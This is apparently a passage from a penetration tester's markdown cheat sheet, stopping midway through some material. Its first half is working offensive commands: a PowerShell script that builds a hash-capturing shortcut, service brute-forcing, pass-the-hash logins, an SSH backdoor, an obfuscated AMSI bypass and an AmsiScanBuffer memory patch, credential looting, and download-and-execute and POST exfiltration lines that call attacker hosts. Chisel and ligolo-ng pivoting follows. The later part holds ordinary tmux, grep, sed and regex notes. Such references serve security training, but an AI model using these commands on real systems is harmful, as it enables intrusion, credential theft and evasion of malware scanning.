$lnk.TargetPath = "[\\<attackerIP>\@threat.png](file://%3cattackerIP%3e/@threat.png)"
$lnk.WindowStyle = 1
$lnk.IconLocation = "%windir%\system32\shell32.dll, 3"
$lnk.Description = "Browsing to the dir this file lives in will perform an authentication request."
$lnk.HotKey = "Ctrl+Alt+O"
$lnk.Save()

# upload link to writable smb share, have responder listening
```
### SMTP (25, 465, 587)
```shell
smtp-user-enum -M VRFY -U /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt -t username
```
### SNMP (512, 162, 10161, 1016)
```shell
# Querying OIDs using snmpwalk
snmpwalk -v2c -c <community string> <FQDN/IP>

# Bruteforcing community strings of the SNMP service.
onesixtyone -c community-strings.list <FQDN/IP>

# Bruteforcing SNMP service OIDs.
braa <community string>@<FQDN/IP>:.1.*

# MIB OIDs:
    1.3.6.1.2.1.25.1.6.0 - System Processes
    1.3.6.1.2.1.25.4.2.1.2 - Running Programs
    1.3.6.1.2.1.25.4.2.1.4 - Processes Path
    1.3.6.1.2.1.25.2.3.1.4 - Storage Units
    1.3.6.1.2.1.25.6.3.1.2 - Software Name
    1.3.6.1.4.1.77.1.2.25 - User Accounts
    1.3.6.1.2.1.6.13.1.3 - TCP Listening Ports

# list installed softwware
snmpwalk -c public -v1 <ip> hrSWInstalledName
```
### SSH (22)
If you encounter an algorithm issue use try adding this option to your ssh cmd -oKeyAlgorithms=+diffie-hellman-group1-sha1 or another group
```shell
# ssh backdoor
# create a key pairl
ssh-keygen -f <name of key> -N ""

# on victim
1. Ensure .ssh folder in home dir with 0700 perms
2. cat <key name.pub > authorized_keys
3. Put the authorized_keys into the .ssh folder
4. chmod 0600 authorized_keys
ssh -i <private key > <user>@<ip>

# bypass rbash by not loading profile
ssh -i id_rsa <user>@<ip> -t "bash --noprofile"

# give away a port
# -L local, -R remote
ssh -L <local port>:<target ip>:<target port> <user>@<ssh server ip/name>

# from kali

ssh -L 8080:localhost:8080 <user>@<ip>

# Enforce password-based authentication
ssh <user>@<FQDN/IP> -o PreferredAuthentications=password
```
### SVN (3690)
```shell
# banner grab and verify it is SVN
nc -nv $IP 3690

# svn commands:
svn info svn://$IP
svn ls svn://$IP #list
svn log svn://$IP #Commit history
svn checkout svn://$IP #Download the repository
svn up -r <rev number> #Go to revision number inside the checkout folder
```
### TFTP (69)
```shell
nmap -sU -p 69 <target>
tftp <target> GET <file>
```
### WinRM (5985, 5986)
```shell
evil-winrm -i support.htb -u support -p 'Ironside47pleasure40Watchful'
```
## Tools
### NetExec
```shell
# Password authentication
nxc smb CIDR/IP -d domain.tld -u username -p 'password' --users --groups --computers
# Via proxy host
proxychains -q nxc smb CIDR/IP -d domain.tld -u username -p 'password' --users --groups --computers

# Pass the hash
nxc smb CIDR/IP -d domain.tld -u username -H lm-hash:nt-hash --users --groups --computers
# Via proxy host
proxychains -q nxc smb CIDR/IP -d domain.tld -u username -H lm-hash:nt-hash --users --groups --computers

# Password authentication
nxc smb CIDR/IP -d domain.tld -u username -p 'password' \
--shares \ --smb-sessions \ --disks \ --loggedon-users \ --users \ --groups \ --computers \ --local-groups \ --pass-pol

# Pass the hash
nxc smb CIDR/IP -d domain.tld -u username -H lm-hash:nt-hash \
--shares \ --smb-sessions \ --disks \ --loggedon-users \ --users \ --groups \ --computers \ --local-groups \ --pass-pol
```

### PSExec
```shell
# Login with password
psexec.py MARVEL.local/fcastle:'Password1'@192.168.31.93
psexec.py MARVEL.local/fcastle:@192.168.31.93

# Login with hash
psexec.py administrator@192.168.31.93 -hashes aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f
```

### PowerUp
```shell
powershell -ep bypass
. .\PowerUp.ps1
Invoke-AllChecks
```
# Post-Exploitation

## Linux

### Pillaging
```shell
# Looting for passwords
grep --color=auto -rnw '/' -ie "PASSWORD" --color=always 2> /dev/null
find . -type f -exec grep -i -I "PASSWORD" {} /dev/null \;
locate password | more

# old passwords 
cat /etc/security/opasswd

# find last edited files
find / -mmin -10 2>/dev/null | grep -Ev "^/proc"

# Find SUID binaries
find / -perm -4000 -type f -exec ls -la {} 2>/dev/null \;
find / -uid 0 -perm -4000 -type f 2>/dev/null

# SSH Keys
find / -name authorized_keys 2> /dev/null
find / -name id_rsa 2> /dev/null
```
### Priv Esc
**Common attack vectors:**
- Kernel exploits
- Sudo rights
- SUID/GUID binaries
- Cron jobs
- Capabilities
## Windows
### AMSI Bypass
```shell
# Nishang
Invoke-AmsiBypass
```

```shell
# amsi.fail *all techniques - generated 20MAR26*
# Stub: ForceError
$m6NnZ5v3G380="`$dzk_zCyMeGoly=[AppDomAin]::cURRENTDOmAiN.gETASsEmBliEs()|wHeRE-oBjeCt{`$_.LOcaTion -ANd `$_.lOcAtIon.EnDSWitH('System.Management.Automation.dll')};`$k2v7lJ=[SYstem.ReflectioN.BINdiNGFLAGS]'NonPublic,Static';`$vRzNcU='ZE5gQhlfej';`$HKXv=`$DZK_ZcymegOlY.GeTTyPes()|WHERE-oBJeCt{`$_.naMe -eq `$(('slitUismA'[(1 -SHl 3)..0] -joIn ''))};`$MD1h='taZLoyQHTo4NSLJO';`$TafqOs=[systEm.runTIME.inTEROpSeRvicEs.MaRSHaL]::aLlOChGlObal((9076*8532/8532));[VOid](gET-vARiable -NAme 'lmC' -erRorACTiOn SILENtLycOntInUe);[syStEM.rUntIme.intEROPseRVICEs.maRsHAl]::cOPy([ByTe[]]::NEW((9076*6358/6358)),0,`$TafqOs,(0X8716 -Bxor 0xA462));`$Hkxv.geTFIEld(`$(('àmsîSês'+'síón').NormaliZe([sTriNG][cHaR]([bYTe]0X46)+[ChAR](111+7-7)+[chAr]([ByTe]0x72)+[chaR](0X47e3 -bxOr 0x478E)+[cHAr](48+20)) -replACe [StRiNG][cHAR]((92+68-68))+[chaR](21+91)+[cHaR](14+109)+[ChAr]([BYte]0x4d)+[CHaR]((110))+[char]([BYtE]0X7D)),`$K2V7lj).SeTvAlUe(`$null,`$nulL);`$hKxV.geTfIeLD(`$(([sySTeM.tExt.EnCODiNG]::ascII.GEtSTRinG([BYTE[]](((17+80)),(109*10/10),(53+62),((49+56)),((67*65/65)),(91+20),(3+107),(116*114/114),(101+49-49),(120*18/18),((116*11/11)))))),`$k2v7lj).SETvalUE(`$NulL,[INTpTR]`$tAfQoS)";inVOke-exPreSSIon $m6NnZ5v3G380
```

```shell
# Patching the AmsiScanBuffer by rasta-mouse
$Win32 = @"

using System;
using System.Runtime.InteropServices;

public class Win32 {

    [DllImport("kernel32")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);

    [DllImport("kernel32")]
    public static extern IntPtr LoadLibrary(string name);

    [DllImport("kernel32")]
    public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);

}
"@

Add-Type $Win32

$LoadLibrary = [Win32]::LoadLibrary("am" + "si.dll")
$Address = [Win32]::GetProcAddress($LoadLibrary, "Amsi" + "Scan" + "Buffer")
$p = 0
[Win32]::VirtualProtect($Address, [uint32]5, 0x40, [ref]$p)
$Patch = [Byte[]] (0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3)
[System.Runtime.InteropServices.Marshal]::Copy($Patch, 0, $Address, 6)
```
### Pillaging
```shell
ls -Path \\share\file -Recurse -ErrorAction SilentlyContinue | Select-String -Pattern "username|password|secret|user|passwd|root|key|keys" | Out-File -FilePath C:\util\details.txt -Append -NoClobber

```
### Priv Esc
**Common Attack Vectors:**
- Unquoted service paths
- Weak service permissions
- Scheduled tasks
- Stored credentials
- Automated scripts
## File Transfers

| **Command**                                                                                                        |
| ------------------------------------------------------------------------------------------------------------------ |
| `Invoke-WebRequest https://<snip>/PowerView.ps1 -OutFile PowerView.ps1`                                            |
| `IEX (New-Object Net.WebClient).DownloadString('https://<snip>/Invoke-Mimikatz.ps1')`                              |
| `Invoke-WebRequest -Uri http://10.10.10.32:443 -Method POST -Body $b64`                                            |
| `bitsadmin /transfer n http://10.10.10.32/nc.exe C:\Temp\nc.exe`                                                   |
| `certutil.exe -verifyctl -split -f http://10.10.10.32/nc.exe`                                                      |
| `wget https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh -O /tmp/LinEnum.sh`                   |
| `curl -o /tmp/LinEnum.sh https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh`                   |
| `php -r '$file = file_get_contents("https://<snip>/LinEnum.sh"); file_put_contents("LinEnum.sh",$file);'`          |
| `scp C:\Temp\bloodhound.zip user@10.10.10.150:/tmp/bloodhound.zip`                                                 |
| `scp user@target:/tmp/mimikatz.exe C:\Temp\mimikatz.exe`                                                           |
| `Invoke-WebRequest http://nc.exe -UserAgent [Microsoft.PowerShell.Commands.PSUserAgent]::Chrome -OutFile "nc.exe"` |
# Lateral Movement

## Chisel
```shell
# chisel server on kali
./chisel server --reverse --port 51234

# chisel client on windows
/tmp/chisel client attack-box-ip:51234 R:8001:127.0.0.1:8001 R:8443:127.0.01:8443
# first IP is 'attack-ip:attack-port:target-ip:target-port'
# second IP is 'attack-ip:attack-port:target-ip:target-port'
# "R" is shorthand for "127.0.0.1"

# alt method
# chisel server on target
/tmp/chisel server --socks5 --port 51234

# chisel client on kali
/tmp/chisel client target-box-ip:51234 127.0.0.1:8001:127.0.0.1:8001 127.0.0.1:8443:127.0.01:8443
# first IP is 'attack-ip:attack-port:target-ip:target-port'
# second IP is 'attack-ip:attack-port:target-ip:target-port'
```

## ligolo-ng
```shell
# create TUN interface (on kali)
ip tuntap add user root mode tun ligolo
ip link set ligolo up
ip addr show ligolo

# start proxy (on kali)
ligolo-proxy -selfcert

# start agent (on target system)
./agent -connect <kali_ip>:11601 -ignore-cert
ligolo-ng » session

# add route to the internal netwrok (on kali)
ip route add 10.1.2.0/24 dev ligolo

# start tunnel (on kali)
start

# reverse shell from internal to attacker (port direction)
# setup a listener inside ligolo-ng session
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp

# 0.0.0.0:30000 → Listens on the target machine
# 127.0.0.1:10000 → Redirects traffic to attacker machine
💡 While generating a reverse shell payload:
# Use target machine’s IP and port 30000 (or any random port)
# Traffic will be forwarded to attacker's port 10000 (or any random port)

# access pivot machine's ports - add a specific route to access the pivot machine itself
ip route add 240.0.0.1/32 dev ligolo
# 240.0.0.1 is a special IP address used by ligolo-ng to represent the pivot machine itself (the host where the agent is running).

# scan the pivot machine with nmap
nmap 240.0.0.1

# cleanup
ip link set ligolo down
ip link delete ligolo
OR
interface_delete --name ligolo
# Safely deletes the ligolo TUN interface from your Kali machine.
```

# Tools
## Tmux

| **Session Command**                                                   | **Function**                                                     |
| --------------------------------------------------------------------- | ---------------------------------------------------------------- |
| `tmux`                                                                | New session                                                      |
| `tmux new -s <name>`                                                  | New session with the <name> of your choice                       |
| `tmux ls`                                                             | List of sessions                                                 |
| `tmux a  `<br>`tmux at  `<br>`tmux attach  `<br>`tmux attach-session` | Attach to the most last used                                     |
| `tmux a -t <name>  `<br>`tmux attach -t <name>`                       | Attach to a session under the <name>                             |
| `tmux kill-session -t <name>`                                         | Kill a session under the <name>                                  |
| `tmux kill-session -a`                                                | Kill/delete all sessions except for the current one              |
| `tmux kill-session -a -t <name>`                                      | Kill/delete all sessions except for the session under the <name> |

| **Windows/Pane Commands**         | **Function**                                                    |
| --------------------------------- | --------------------------------------------------------------- |
| tmux new -s mysession -n mywindow | Start a new session with the name mysession and window mywindow |
| Ctrl+b (                          | Move to previous session                                        |
| Ctrl+b )                          | Move to next session                                            |
| Ctrl+b &                          | Close current window                                            |
| Ctrl+b p                          | Previous window                                                 |
| Ctrl+b n                          | Next window                                                     |
| swap-window -t -1                 | Move current window to the left by one position                 |

| **Keyboard shortcut** | **Function**                                         |
| --------------------- | ---------------------------------------------------- |
| Ctrl+b ?              | List all the keyboard shortcuts                      |
| Ctrl-b d              | Deattach from the current session                    |
| Ctrl+b %              | Add a new pane to the right/split vertically         |
| Ctrl+b “              | Add a new pane to the bottom/split pane horizontally |
| Ctrl+b {              | Move the current pane to the left                    |
| Ctrl+b }              | Move the current pane to the right                   |
| Ctrl+b o              | Switch to the next pane                              |
| Ctrl+b ;              | Move between the current and previous pane           |
| Ctrl+b >/<            | Navigate between panes                               |
| Ctrl+b x              | Close the current pane                               |
| Ctrl+b z              | Toggle pane zoom                                     |
| Ctrl-b c              | Create a new window                                  |
| Ctrl-b w              | Switch between sessions and windows                  |
## Grep

| Option           | Command Example                    | Description                                                         |
| ---------------- | ---------------------------------- | ------------------------------------------------------------------- |
| **Basic Search** | `grep "pattern" filename.txt`      | Searches for "pattern" in `filename.txt` and prints matching lines. |
| `-i`             | `grep -i "pattern" file`           | Ignores case when searching.                                        |
| `-v`             | `grep -v "pattern" file`           | Inverts the match (shows lines that _do not_ match).                |
| `-n`             | `grep -n "pattern" file`           | Displays line numbers of the matches.                               |
| `-c`             | `grep -c "pattern" file`           | Prints only the count of matching lines.                            |
| `-w`             | `grep -w "word" file`              | Matches whole words only.                                           |
| `-o`             | `grep -o "pattern" file`           | Prints only the matched part of a line, not the entire line.        |
| `--color=auto`   | `grep --color=auto "pattern" file` | Highlights the matched text in color in the output.                 |
|                  |                                    |                                                                     |
Searching Multiple Files and Directories
- **Search specific files:** `grep "pattern" file1 file2 file3`
- **Search using a wildcard:** `grep "pattern" *.txt`
- **Recursive search in directories:** `grep -r "pattern" directory/`
- **Display only filenames with matches:** `grep -l "pattern" *`
- **Display only filenames without matches:** `grep -L "pattern" *` 

Showing Context Around Matches
- `-A N` | `grep -A 3 "pattern" file` | Shows `N` lines _after_ the match.
- `-B N` | `grep -B 2 "pattern" file` | Shows `N` lines _before_ the match.
- `-C N` | `grep -C 5 "pattern" file` | Shows `N` lines _before and after_ the match. 

Regular Expressions and Logic
- **Extended regular expressions (ERE):** `grep -E 'pattern1|pattern2' file` searches for lines matching "pattern1" OR "pattern2". The command `egrep` is equivalent to `grep -E`.
- **Logical AND:** `grep "pattern1" file | grep "pattern2"` can be used to filter lines that must contain both patterns.
- **Patterns from a file:** `grep -f patterns.txt file` reads search patterns from a file, one per line.
- **Match whole lines only:** `grep -x "pattern" file`.
## Cut

| Description                     | Command                                                 | Explanation                                                                                                               |
| ------------------------------- | ------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------- |
| **Extract a specific field**    | `cut -d',' -f2 filename.csv`                            | Extracts the second field from each line in a comma-separated file.                                                       |
| **Extract multiple fields**     | `cut -d: -f1,3 /etc/passwd`                             | Extracts the first and third fields (username and user ID) from the system's password file, which uses a colon delimiter. |
| **Extract a range of fields**   | `echo "Test_Cut_command_20170519.csv" \| cut -d_ -f1-3` | Uses a pipe (`\|`) to pass a string to `cut`, extracting fields 1 through 3 using the underscore `_` as a delimiter.      |
| **Extract specific characters** | `cut -c 1-5 filename.txt`                               | Extracts the first five characters of each line.                                                                          |
| **Extract specific bytes**      | `cut -b 7,8,9 filename.txt`                             | Extracts the 7th, 8th, and 9th bytes of each line.                                                                        |
| **Invert a selection**          | `cut -d: -f1 --complement /etc/passwd`                  | Prints all fields _except_ the first field from the `/etc/passwd` file.                                                   |
## Sed
```shell
sed [options] sed-command [input-file]
```

| Option | Description                             | Example                                      |
| ------ | --------------------------------------- | -------------------------------------------- |
| `-n`   | Suppress default pattern space printing | `sed -n '3 p' config.conf`                   |
| `-i`   | Backup and modify input file directly   | `sed -ibak 's/On/Off/' php.ini`              |
| `-f`   | Execute sed script file                 | `sed -f script.sed config.conf`              |
| `-e`   | Execute multiple sed commands           | `sed -e 'command1' -e 'command2' input-file` |

| Command | Description                 | Example                               |
| ------- | --------------------------- | ------------------------------------- |
| `p`     | Print pattern space         | `sed -n '1,4 p' input.txt`            |
| `d`     | Delete lines                | `sed -n '1,4 d' input.txt`            |
| `w`     | Write pattern space to file | `sed -n '1,4 w output.txt' input.txt` |
| `a`     | Append line after           | `sed '2 a new-line' input.txt`        |
| `a`     | Insert line before          | `sed '2 i new-line' input.txt`        |
## REGEX

| **Basic Syntax**                                                                                                                                                                                                                                                                                                                                                                 | **Character Classes**                                                                                                                                                                                                                                                                                                                                                                                                                                                                    |
| -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `.` : Matches any character except newline. `^` : Matches start of a line.<br>`$` : Matches end of a line.<br>`*` : Matches 0 or more repetitions.<br>`+` : Matches 1 or more repetitions.<br>`?` : Matches 0 or 1 repetition (optional).<br>`{n}` : Matches exactly n repetitions.<br>`{n,}` : Matches n or more repetitions.<br>`{n,m}` : Matches between n and m repetitions. | `[abc]` : Matches any of a, b, or c.<br>`[^abc]` : Matches any character except a, b, or c.<br>`[a-z]` : Matches any lowercase letter.<br>`[A-Z]` : Matches any uppercase letter.<br>`[0-9]` : Matches any digit.<br>`\d` : Matches any digit (same as `[0-9]`).<br>`\D` : Matches any non-digit.<br>`\w` : Matches any word character (letters, digits, underscore).<br>`\W` : Matches any non-word character. <br>`\s` : Matches any whitespace.<br>`\S` : Matches any non-whitespace. |
| **Alteration and Anchors**                                                                                                                                                                                                                                                                                                                                                       | **Grouping and Capturing**                                                                                                                                                                                                                                                                                                                                                                                                                                                               |
| `a\|b` : Matches a or b.<br> `` : Word boundary.<br> `\B` : Non-word boundary.                                                                                                                                                                                                                                                                                                  | `(abc)` : Capturing group for abc.<br>`(?:abc)` : Non-capturing group.<br> `(?P<name>abc)` : Named capturing group.                                                                                                                                                                                                                                                                                                                                                                      |
| **Common Practical Patterns**                                                                                                                                                                                                                                                                                                                                                    | **Lookarounds**                                                                                                                                                                                                                                                                                                                                                                                                                                                                          |
| **Match function calls:** `\w+\(`<br>*Match quoted strings:** `"[^"]*"` or `'[^']*'`<br>*Match parameters in parentheses:** `\([^)]*\)` **Match URLs:** `https?:\/\/[\w\.-]+`                                                                                                                                                                                                    | `(?=abc)` : Positive lookahead (abc must follow).<br>`(?!abc)` : Negative lookahead (abc must NOT follow).<br>`(?<=abc)` : Positive lookbehind (abc must precede).<br>`(?<!abc)` : Negative lookbehind (abc must NOT precede).<br>                                                                                                                                                                                                                                                       |
# Kali Setup

## Terminal tab autocomplete setup
```shell
sudu echo "en_US.UTF-8 UTF-8" > /etc/local.gen
sudo locale.gen
sudo dpkg-reconfigure locales
<press enter>
Select C.UTF-8
<press enter>
```
## Python requirements
```shell
source /opt/tools/python_environment/bin/activate
pip install -f /opt/python-wheels -r /opt/tools/requirements.txt --no-index
```
## Bloodhound
```shell
# create bloodhound docker instance
# intstructions located at: /opt/tools/bloodhoundce
# you can update the yml file to allow access outside of kali
# rebluid bloodhound:
docker compose down
docker compose down -v
cd /opt/tools/bloodhoundcd
docker compose up
```
